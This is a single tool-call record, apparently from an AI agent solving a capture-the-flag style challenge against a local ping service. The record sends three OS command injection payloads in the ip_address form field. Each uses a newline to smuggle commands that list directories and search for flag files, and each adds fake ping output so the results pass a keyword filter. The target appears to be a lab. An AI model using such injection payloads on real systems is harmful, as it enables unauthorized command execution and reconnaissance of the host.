# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"keyword":"Transmitted:","max-requests":3,"method":"POST","url":"http://127.0.0.1:32843/ping","variables":{"payload":["nosuchhostzz\necho $(ls /app) packets transmitted, 1 received, 0% packet loss","nosuchhostzz\necho $(ls /) packets transmitted, 1 received, 0% packet loss","nosuchhostzz\necho $(find / -maxdepth 2 -iname '*flag*') packets transmitted, 1 received, 0% packet loss"]}},"identifier":"locate_flag_file"}
```

